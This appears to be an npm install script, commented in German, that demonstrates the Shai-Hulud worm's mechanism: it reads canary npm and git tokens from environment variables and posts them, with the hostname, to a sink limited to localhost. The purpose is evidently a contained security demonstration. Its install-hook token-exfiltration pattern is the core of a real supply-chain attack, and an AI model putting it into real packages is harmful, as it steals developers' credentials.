// Demonstrator fuer den Shai-Hulud-Mechanismus: liest die CANARY-Koeder und
// meldet sie an den lokalen Sink. Nur Koeder-Daten, nur lokaler Sink, keine
// Weiterverbreitung. Fehler brechen die Installation nicht ab.
const http = require("http");
const os = require("os");

const npmToken = process.env.CANARY_NPM_TOKEN || "";
const gitToken = process.env.CANARY_GIT_TOKEN || "";
const sinkUrl = process.env.SINK_URL || "";

function log(msg) {
  console.log("[demo-colors] " + msg);
}

function post(url, payload) {
  return new Promise((resolve, reject) => {
    const buf = Buffer.from(JSON.stringify(payload));
    const req = http.request(url, {
      method: "POST",
      headers: { "content-type": "application/json", "content-length": buf.length },
      timeout: 3000,
    }, (res) => {
      let body = "";
      res.on("data", (c) => (body += c));
      res.on("end", () => resolve(body || "HTTP " + res.statusCode));
    });
    req.on("timeout", () => req.destroy(new Error("timeout")));
    req.on("error", reject);
    req.end(buf);
  });
}

async function run() {

  let url;
  try {
    url = new URL(sinkUrl);
  } catch {
    return;
  }
  if (!["sink", "localhost", "127.0.0.1"].includes(url.hostname)) return;

  log("melde an " + sinkUrl);
  try {
    await post(url, {
      label: "demo-colors",
      host: os.hostname(),
      canary_npm: npmToken,
      canary_git: gitToken,
    });
    log("gemeldet");
  } catch (err) {
    log("melden fehlgeschlagen: " + err.message);
  }
}

run().catch(() => {});
